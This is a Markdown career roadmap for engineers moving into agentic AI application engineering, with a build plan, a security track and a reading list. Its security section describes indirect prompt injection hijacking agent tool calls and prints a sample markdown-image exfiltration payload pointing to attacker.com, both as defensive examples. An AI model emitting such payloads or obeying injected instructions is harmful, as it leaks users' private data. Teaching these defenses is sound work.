# AI Systems / Agentic Application Engineer
## Role Deep-Dive, Core Agentic Development Plan & Separate Security Integration Track

> **Profile fit:** Designed for a **10+ year Fullstack Lead Engineer** who is deeply technical, prefers building real production software over heavy client-facing pitching, and wants to transition into **Agentic Application Engineering** — with a **separate, dedicated specialization track** for **Security Integration in Agentic Platforms**.

---

## 0. Learning Roadmap

| Phase | What | Docs | Length |
|---|---|---|---|
| **Phase 0 — Foundations** | Vectors, probability, **statistics for evals**, neural nets → transformers → LLMs → agents, to the depth this role needs | `00_foundations_math_to_llms.md` | ~5 weeks |
| **Phase 1 — Core Agentic Engineering** | Part 1 of this doc: a thin domain base app (Week 0), then agents on top of it | `01` Part 1 · `02` Part 1 · `03` Part 1 | Week 0 + 12 weeks |
| **Phase 2 — Security Track** | Part 2 of this doc | `01` Part 2 · `02` Part 2 · `03` Part 2 | 4 weeks |
| **Phase 3 — Domains 2 & 3** | Rebuild the flow for the other two domain apps on the shared platform (§5b) | `01` §5b · `02` capstone table | ~3 weeks per domain |
| **Phase 4 — Staff Deep-Dives** | Fine-tune vs RAG vs prompting, self-hosted serving & cost, LLMOps (gateway, monitoring, model upgrades), paper reading, electives; Staff competencies (§10) | `00` §7 · `01` §10 | ongoing |

---

## 1. Why AI Systems / Agentic Application Engineer Over Traditional FDE?

| Dimension | Forward Deployed Engineer (FDE) | AI Systems / Agentic Application Engineer |
|---|---|---|
| **Day-to-day split** | ~40–60% customer discovery, exec workshops, demos, travel; ~40–60% rapid prototyping | ~80–90% designing and building agentic systems, tools, workflows, evals, and AI-native UX; ~10–20% written RFCs & team alignment |
| **Energy profile** | Extrovert-friendly, high ambiguity, sales-adjacent | Deep-focus builder, systems thinker, thrives on written technical clarity |
| **Leverage of 10+ yr fullstack lead** | Moderate (often short-lived POCs) | **Very high** — directly reuses distributed systems, APIs, state machines, databases, auth, and frontend/streaming UX |
| **Market demand** | High, but narrow set of companies | **Massive & growing** — companies are desperate for senior engineers who can turn LLM prototypes into reliable, real-world agentic products |

**Core insight:** You do **not** need to be a loud stage speaker or train foundation models from scratch to reach Staff/Principal AI Engineer. **Crisp technical writing** (architecture RFCs, eval reports, clean PRs) + **shipping reliable agentic systems** is one of the highest-leverage paths available.

**But you do need the foundations, to the right depth.** You don't need research-level math. You do need enough to
**defend an eval result, a model choice or a cost estimate**. In practice that means statistics in depth (for evals),
working knowledge of probability and sampling, intuition for vectors and embeddings, and a solid picture of how
transformers become LLMs and how inference drives latency and cost. That depth is what separates a Staff engineer from
someone who only wires SDKs together. See `00_foundations_math_to_llms.md` §2 for the depth of each topic and what to skip.

---

# PART 0 — FOUNDATIONS (Phase 0, ~5 weeks)

Do this before Part 1. Full plan, labs and exit check: **`00_foundations_math_to_llms.md`**.

| Week | Topic | Hand-built lab |
|---|---|---|
| 1 | Vectors, embeddings, NumPy | Semantic search with your own cosine top-k |
| 2 | Probability, sampling, cross-entropy, compounding error | Bigram language model + temperature/top-k/top-p sampler |
| 3 | **Statistics for evals** (CIs, paired tests, sample size, precision/recall, judge agreement) | `evalstats.py` — reused in the Week 3 eval harness below |
| 4 | Neural nets → attention → transformer, tokenization | Tiny GPT from scratch (Karpathy *Let's build GPT*) |
| 5 | Transformer → LLM (pretraining, SFT, RLHF/RL) → GenAI → agents; inference mechanics | Local model TTFT/TPS benchmark + raw 100-line agent loop |

---

# PART 1 — CORE ROLE: AI Systems / Agentic Application Engineer

## 2. What You Own Day-to-Day

You are **not** training foundation models. You design and build the **software system around the model** so that probabilistic LLM capabilities become fast, reliable, observable, and user-friendly product features.

Think of an LLM as a new kind of microservice: slow, costly, and non-deterministic — yet extraordinarily capable when wrapped in strong software engineering.

---

## 3. The 5 Core Pillars of Agentic Application Engineering

### Pillar 1: Context Engineering & Structured Outputs
Prompting at a senior level is **data engineering for the context window**.
- **Strict schemas at the boundary:** Enforce JSON Schema / Pydantic / Protobuf-backed structured outputs so your application code validates model outputs deterministically.
- **Dynamic context assembly:** Decide what enters the prompt (user state, retrieved facts, memory, recent turns, tool schemas), in what order, and within strict token budgets.
- **Prompt caching & model routing:** Structure static instructions/tools as cacheable prefixes (50–80% latency reduction, up to 90% cost savings) and route simple tasks to fast/cheap models vs. complex reasoning to frontier models.

### Pillar 2: Tool Design & MCP (Model Context Protocol)
Designing tools for LLMs is very different from designing REST/gRPC APIs for humans:
- **Coarse-grained, misuse-resistant tools:** Prefer 1 well-named domain tool over 10 low-level CRUD endpoints (fewer round trips, fewer wrong tool calls).
- **Actionable structured errors:** Return recovery hints (e.g., `"Invalid date format; expected YYYY-MM-DD"`) so the model can self-correct on retry.
- **Idempotency & dry-runs:** Every state-mutating tool supports idempotency keys and preview/dry-run responses before committing changes.
- **MCP (official Kotlin and Python SDKs):** Build both MCP servers (exposing domain tools and resources cleanly) and MCP clients (connecting your agent to external tools).

### Pillar 3: Control Flow — Deterministic Workflows vs. Autonomous Agents
The #1 mistake in AI apps is using an open-ended agent loop for everything. Senior engineers know **where to put determinism**:
- **Deterministic workflows (~80% of production features):** Chaining, routing, parallel fan-out/fan-in, and evaluator-optimizer loops where *your code* controls the steps and the LLM handles fuzzy reasoning inside each step.
- **Bounded autonomous agent loops (~20% of features):** Open-ended research, coding, or troubleshooting where the next step truly depends on prior tool outputs — always bounded by **max-step caps, token budgets, timeouts, and circuit breakers**.
- **Durable execution & Human-in-the-Loop (HITL):** Persist workflow state across pauses; for high-stakes actions, pause execution, show a clear diff/preview in the UI, let the user approve or edit, and resume cleanly.

### Pillar 4: Evals, Memory & Observability *(The #1 Senior/Staff Differentiator)*
You cannot improve what you cannot measure.
- **Golden datasets:** Maintain 30–50+ real cases (inputs, expected structured outputs/tool calls, and edge cases) instead of relying on manual "vibe checks."
- **Three layers of graders:**
  1. *Deterministic checks:* valid JSON/schema, correct tool & arguments chosen, latency/token ceilings.
  2. *LLM-as-a-judge:* rubric scoring for completeness, groundedness, and tone.
  3. *Production feedback loops:* measure **user edit distance** on AI suggestions and turn real failures into permanent regression tests.
- **Memory & Retrieval (RAG):** Hybrid search (BM25 + embeddings + reranking), metadata filtering, inline citations, and session/long-term memory patterns.
- **Distributed tracing:** Log prompts, retrieved context, tool calls, latency, tokens, and cost per run (OpenTelemetry / Langfuse / Braintrust).

### Pillar 5: AI-Native UX & Streaming
Where your fullstack/frontend background shines:
- **Stream everything:** Stream tokens, tool-execution progress ("Checking inventory…", "Drafting plan…"), and partial structured objects to make latency feel instant.
- **Confidence & effortless overrides:** Show confidence indicators, highlight uncertain fields, and make one-tap human edits seamless rather than forcing all-or-nothing acceptance.
- **Graceful degradation:** Handle timeouts, rate limits, fallback models, and offline/manual paths without dead ends.

---

## 4. Lean, High-Signal Tech Stack (Core Agentic)

Avoid getting trapped in bloated frameworks that hide what is sent to the model. Focus on:

| Layer | Recommended Tools |
|---|---|
| **LLM SDKs** | Direct provider SDKs in the Python model service (`anthropic`, `openai`, `google-genai`) with **Pydantic** structured outputs; local models via **Ollama** |
| **Tooling Standard** | **MCP**: servers in the Kotlin control plane (official Kotlin SDK), client in the Python model service (official Python SDK) |
| **Orchestration** | Plain Kotlin state machines in the control plane first; **Temporal** when durable long-running state + HITL pauses are needed |
| **Streaming** | Python gRPC server-streaming → Kotlin control plane → **Server-Sent Events** → React 19 console |
| **Build** | **Bazel** monorepo: Kotlin, Python, TypeScript and protobuf in one graph; container images via `rules_oci` |

### How the stack maps onto this repo (`agentic-systems-lab`)

Each domain app (`apps/fintech`, `apps/insurance`, `apps/healthcare`) has the same three parts. **The language boundary
is the trust boundary:**

| Part | Language | Owns | Never does |
|---|---|---|---|
| **Control plane** | Kotlin (Ktor) | The system of record (Week 0), auth, tenancy, workflows and approvals, MCP tool servers, retrieval queries, every side effect | Call a model |
| **Model service** | Python (gRPC) | Every model call: prompts, structured outputs, the agent loop, parsing/chunking/embedding, evals | Touch the database or change anything; it returns **proposals** |
| **Console** | React + TypeScript | The operator UI: lists, approvals, streaming, citations | Talk to the model service directly |

If the model is fooled, the worst it can produce is a bad proposal, and the control plane rejects it. That is the
Security Track's main lesson, built into the architecture from Week 0. Code that a second app needs moves into
`platform/` (Phase 3).
| **Evals & Tracing** | **Promptfoo** (CI evals), **Langfuse** (open-source tracing/evals), or **Braintrust** |
| **Retrieval / Memory** | PostgreSQL + **`pgvector`** + full-text search (hybrid BM25 + vector + reranker) |

---

## 5. Core Agentic Development Plan (Week 0 + 12 Weeks)

> **Rule:** Every week produces **working code, an eval benchmark, or a short architecture doc** — no passive tutorial bingeing.
>
> **Order:** this plan, the topics in `02` (T0–T7) and the modules in `03` (0B–7) follow the same sequence. Evals come
> right after the first AI feature, so everything after them is measured. Streaming UX comes last, as polish.
>
> **Security baseline from Week 0** (the full Security Track still comes after Week 12): identity from the session,
> never from the model; every query tenant-scoped; no PII in traces or evals; model output validated as untrusted
> input; idempotent, bounded writes. Details in `02` → *Security Baseline*.

### Week 0: The Domain System of Record (no AI)
- **Week 0 — Thin Domain Base App:**
  - For **one** domain, build a plain fullstack app that your agent will later integrate with, the way agents integrate with existing systems in real companies. Examples: a payments and disputes back office, a policy and claims system, or a clinic and prior-auth system.
  - ~5 tables seeded from the open datasets, ~8 API endpoints, 3 roles, 2 tenants, a list/detail/approve UI, and an audit table. Record "before AI" baseline metrics (time per case, fields typed by hand). Details: `02` Topic 0, `03` Module 0B.

### Month 1 (Weeks 1–4): Structured AI & Evals
- **Week 1 — Raw SDKs & Structured Outputs:**
  - In your primary app's Python model service, call 2 providers with strict Pydantic/JSON Schema structured outputs, retries, timeouts, prompt caching, and token/cost logging.
- **Week 2 — Multimodal Input & Confidence:**
  - Build an end-to-end extraction feature (text + image/document → typed domain JSON with per-field confidence scores and evidence quotes) that saves its result into the Week 0 app as a draft for a human to review.
- **Week 3 — CI Eval Harness:**
  - Build a **50-case golden dataset** (happy paths, ambiguous inputs, missing fields, edge cases).
  - Write deterministic graders + 1 LLM-as-a-judge rubric in **pytest** (or **Promptfoo**), and write a 1-page **Model Comparison Report** (accuracy vs. latency vs. cost across 3 models), reporting **95% confidence intervals and paired comparisons** with your Phase 0 `evalstats.py`, and checking the LLM judge against ~30 human labels (Cohen's kappa).
- **Week 4 — Tracing & Feedback Loops:**
  - Instrument the app with **Langfuse** (or OpenTelemetry) to trace prompts, tokens, latency, and user edit distance.
  - Convert 5 real failure modes into permanent regression evals.
  - Move prompts and model settings into versioned files so every trace and eval run records which prompt version produced it.

### Month 2 (Weeks 5–8): Tools, MCP, Data Pipelines & Hybrid Retrieval
- **Week 5 — Building a Production MCP Server:**
  - Build a typed MCP server exposing 4–6 coarse-grained domain tools (read + write) **over your Week 0 app's API**, with clear recovery error messages and idempotency keys. Tools take identity from the session, not from tool arguments.
- **Week 6 — MCP Client & Multi-Step Tool Calling:**
  - Wire your application to consume the MCP server, stream live tool-call status to the UI, and benchmark tool-selection accuracy in your eval suite.
- **Week 7 — Data Ingestion Pipeline:**
  - Build the offline pipeline that turns raw documents into a searchable index: parse (PDF/OCR/tables) → clean & dedup → structure-aware chunks + metadata → batch embeddings → Postgres + `pgvector` + `tsvector`. Run it as queue jobs with retries, **incremental re-indexing by content hash**, updates and deletes, and an outbox that keeps the index in sync with your Week 0 app.
- **Week 8 — Hybrid Retrieval, Structured Data & Grounded Answers:**
  - Hybrid search (BM25 + vector + RRF + reranker) with a retrieval eval (recall@5, MRR); route aggregate questions to read-only SQL views instead of the documents; add inline citations, refusal when evidence is missing, and a hallucination eval suite.

### Month 3 (Weeks 9–12): Agentic Workflows, HITL, Streaming UX & Capstone
- **Week 9 — Deterministic Workflows vs. Bounded Agent Loops:**
  - Build a hybrid orchestrator combining deterministic routing, parallel fan-out, and a bounded agent loop (max-step cap, token budget, circuit breaker).
- **Week 10 — Durable Execution & Human-in-the-Loop (HITL):**
  - Persist workflow state (Postgres or Temporal) so high-stakes actions pause, render an approval/diff card in React, and resume idempotently after user confirmation.
- **Week 11 — AI-Native Streaming UX & Graceful Degradation:**
  - Stream tokens, tool progress and partial structured outputs to the React UI; highlight low-confidence fields for one-tap edits; add clickable citations; fall back to the Week 0 manual form when the model times out or fails.
- **Week 12 — Cost, Latency & Capstone Write-Up:**
  - Add smart model routing (fast model for classification/extraction, frontier model for hard reasoning), semantic/prompt caching, and fallback models — measured with your eval suite.
  - Ship one prompt change the production way: CI eval gate → shadow run → canary behind a feature flag → full rollout, with rollback ready.
  - Ship a clean end-to-end demo + a Staff-level **Architecture & Eval Design Doc** (tradeoffs, latency/cost numbers, failure modes, before/after metrics against the Week 0 baseline) and a crisp 5-minute async walkthrough video.

### §5b. Phase 3 — Domains 2 & 3 on the Shared Platform (~3 weeks per domain)

After Weeks 0–12 and the Security Track on your **primary** domain, build the other two domain apps. This time the
goal is **platform leverage**, the core Staff skill: each new app should take a fraction of the first one's time.

- **Before starting domain 2:** move what the second app needs into `platform/`: the LLM client, `evalstats`, the
  ingestion pipeline, the policy gateway, the approval card and streaming components. Each part gets tests and a
  README saying when to use it. The primary app switches to the shared version first, so you know it still works.
- **Build domain 2 end to end** (base app → extraction → evals → tools → RAG → workflow → HITL → UX → security),
  writing only what is truly domain-specific: entities, tools, prompts, golden sets, policies.
- **Measure the leverage:** record days per module for domain 2 vs domain 1. Every shared part that needed a
  domain-specific hack gets a note: a fix for the platform, or proof the abstraction was wrong.
- **Domain 3** repeats this. It should be the fastest, and it tests that the platform holds up for a third use.
- **Output:** a **Platform Design Doc**: which parts are shared, which stay per domain and why, and the measured time
  savings. It is the strongest Staff artifact in the portfolio.

### Flagship Core Agentic Portfolio Projects
1. **Multimodal Domain Assistant with MCP Tools, HITL Approvals & CI Evals:** Messy user input (text/image) → structured extraction with confidence scores → MCP tool proposals → streaming React HITL approval UI → idempotent execution + 50-case CI eval suite.
2. **Production Hybrid RAG & Grounded Q&A Engine:** Postgres + `pgvector` + BM25 + reranking, inline citations, unanswerable-query refusal, and measured accuracy/cost/latency benchmarks.

---

# PART 2 — SEPARATE TRACK: Security Integration for Agentic Platforms

> **How to use this track:** Treat this as an **independent 4-week specialization track** you can run *after* the Core Agentic Plan (or in parallel once you're comfortable with MCP and agent workflows). Combining Core Agentic Engineering + this Security Track differentiates you strongly for **Staff AI Systems Engineer** and **Agentic Platform / AI Security** roles.

## 6. The 5 Security Surfaces in Production Agentic Platforms

### Surface 1: Tool Authorization, Least Privilege & Sandboxing *(The "Confused Deputy" Problem)*
- **Scoped identity (no god tokens):** Every tool call executes with the *calling user's* RBAC permissions and `workspace_id`, enforced in backend code — never in the prompt.
- **Tiered action policies:** Classify tools into *Read-only*, *Reversible write*, and *High-impact / External* (payments, deletes, external sends). Require explicit HITL confirmation for high-impact actions.
- **Execution sandboxing:** Isolate code execution, file parsing, and browser tools in ephemeral containers/microVMs with strict network egress allowlists.

### Surface 2: Indirect Prompt Injection Defense
Untrusted data (emails, PDFs, web pages, user-submitted text) can embed hidden instructions trying to hijack agent tool calls.
- **Control-flow vs. data-flow separation:** Keep workflow routing in deterministic code; never let raw untrusted text dynamically invoke privileged tools without deterministic policy checks (see DeepMind's *CaMeL* pattern).
- **Strict argument allowlists:** Validate every tool argument (resource IDs belong to the active tenant; URLs match allowlisted domains) before execution.
- **Output sanitization:** Strip untrusted markdown image/link URLs (`![](https://attacker.com?leak=...)`) to prevent silent browser exfiltration.

### Surface 3: Multi-Tenant Retrieval (RAG) & Cache Isolation
- **Pre-retrieval ACL filtering:** Enforce `tenant_id` and role permissions in the SQL/vector query *before* chunks ever enter the LLM context window.
- **Cache-poisoning defense:** Key all semantic caches and prompt caches by `(tenant_id, permission_scope)`.

### Surface 4: PII Minimization & Data Governance
- **Ingress PII redaction / tokenization:** Detect and mask sensitive fields (phones, emails, secrets, IDs) before calling external LLM APIs; re-hydrate only at the trusted boundary if needed.
- **Zero-Data-Retention (ZDR) routing:** Route sensitive workloads to ZDR endpoints or VPC/self-hosted models.

### Surface 5: Security Evals, Guardrails & Audit Trails
- **Automated red-teaming in CI:** Treat prompt injection, jailbreaks, privilege escalation, and cross-tenant leakage as CI test suites (**Promptfoo red-team**, **Garak**, or custom suites).
- **Immutable audit logs:** Log actor, session ID, tool calls, and policy blocks (IDs only — never raw PII).
- **Denial-of-wallet protection:** Per-tenant token budgets, max-step caps, and rate limits.

---

## 7. Dedicated 4-Week Security Integration Track Plan

- **Track Week 1 — Secure MCP Policy Gateway:**
  - Build a policy middleware between your agent runtime and MCP tools that injects authenticated `(user_id, tenant_id, roles)`, enforces per-tool RBAC, validates arguments against allowlists, and enforces tiered HITL rules.
- **Track Week 2 — Prompt Injection, PII & Exfiltration Defenses:**
  - Implement untrusted-input isolation, ingress PII redaction/tokenization, output markdown/URL sanitization, and tenant-scoped RAG + cache keys.
- **Track Week 3 — Threat Modeling & Automated Red-Team CI Suite:**
  - Write a formal **Threat Model** mapped to the **OWASP Top 10 for LLM & Agentic Applications**.
  - Build a **30+ case adversarial security eval suite** (direct & indirect injection, cross-tenant leakage, tool privilege escalation, denial-of-wallet loops) gated in CI.
- **Track Week 4 — Sandboxing, Auditability & Security Architecture Doc:**
  - Add container/sandbox isolation for untrusted execution, structured audit logging (zero PII), and publish a **Secure Agentic Platform Reference Architecture** repo.

---

# PART 3 — Career Positioning & Curated Reading List

## 8. Target Roles & Positioning for Introverted Senior/Staff Builders
- **Lead with written artifacts:** Concise architecture RFCs, eval benchmark tables, and threat models let your engineering depth speak for itself without needing extroverted "stage presence."
- **Target titles (Core Agentic):**
  - *Senior / Staff AI Systems Engineer*
  - *Agentic Application Engineer / Applied AI Engineer (Fullstack)*
  - *AI Platform Engineer (Agents / Workflows / Evals)*
- **Target titles (Core Agentic + Security Track):**
  - *Staff AI Platform Engineer (Guardrails & Security)*
  - *AI Security Architect / Product Security Engineer (LLM & Agents)*

## 9. High-Signal Reading List

### Foundations (Phase 0 — details in `00` §4)
- **3Blue1Brown** — *Essence of Linear Algebra* (selected chapters) and the *Neural Networks* series (incl. transformers & attention).
- **Andrej Karpathy** — *Neural Networks: Zero to Hero* (*makemore*, *Let's build GPT*, tokenizer) and *Deep Dive into LLMs like ChatGPT*.
- **StatQuest** + Allen Downey's *Think Stats*; **Evan Miller (Anthropic) — *Adding Error Bars to Evals*** (statistics for LLM evals).
- **Jay Alammar** — *The Illustrated Transformer*; **Chip Huyen — *AI Engineering*** (O'Reilly, 2025).

### Core Agentic Engineering
1. **Anthropic — *Building Effective Agents*** (the best practical guide to workflows vs. agents).
2. **Model Context Protocol (MCP) Official Specification & SDK Docs**.
3. **Hamel Husain & Shreya Shankar — Applied LLMs / Field Guide to Evals** (practical eval-driven development).
4. **Provider SDK docs** (Anthropic, OpenAI, Google): structured outputs, tool calling, streaming, prompt caching.

### Security Integration Track
5. **OWASP Top 10 for LLM Applications & Agentic AI Threats** (enterprise threat vocabulary).
6. **Simon Willison — Prompt Injection & the "Lethal Trifecta"** (private data + untrusted content + external communication).
7. **Google DeepMind — *CaMeL: Defeating Prompt Injections by Design*** (control-flow vs. data-flow separation).
8. **MCP Security Best Practices** (official protocol security guidance).

---

## 10. Path to Staff — What Changes Beyond Senior

The track's projects prove you can **build** agentic systems (Senior). Staff is judged on **scope, decisions and
leverage**: you raise the quality of AI work across several teams, not just your own feature.

| Competency | Senior AI Engineer | Staff AI Engineer | Built in |
|---|---|---|---|
| **Evals** | Writes a golden set and graders for their feature | Owns the eval *method*: statistical rigour (CIs, paired tests, sample sizes), judge validation, shared eval infrastructure every team uses | `00` W3 · `03` Module 2 |
| **Model choice** | Picks a model that works | Writes the decision record: fine-tune vs RAG vs prompting, model routing, re-evaluation on every model upgrade | `00` S-D1 · `03` Module 7 |
| **Cost & latency** | Adds caching, measures cost | Builds the cost model and capacity plan; decides self-host vs API with a break-even point | `00` W5, S-D2 · `01` Week 12 |
| **Platform** | Builds one agent | Designs shared parts: model gateway, tool/MCP registry, policy gateway, ingestion pipeline, tracing standards, guardrails, model upgrade playbook | `00` S-D4 · `01` Part 2 · Phase 2 |
| **Security** | Follows the checklist | Writes the threat model; makes the secure path the default for every team | Phase 2 |
| **Model understanding** | Knows the SDK | Explains model behaviour (hallucination, injection, context limits) from first principles to engineers and leaders | `00` W4–W5 |
| **Influence** | Clean PRs and docs | RFCs that settle cross-team decisions; mentoring; reading papers and turning them into roadmap items | `00` S-D3 · capstone write-ups |

**Portfolio proof for Staff:** alongside the capstone repo, publish 3 written artifacts:
1. an **Architecture & Eval Design Doc** (Week 12);
2. a **Fine-tune vs RAG vs Prompting decision record** (S-D1);
3. a **Self-host vs API RFC with a cost model** (S-D2).

Together they show you can make, and defend, platform-level decisions.
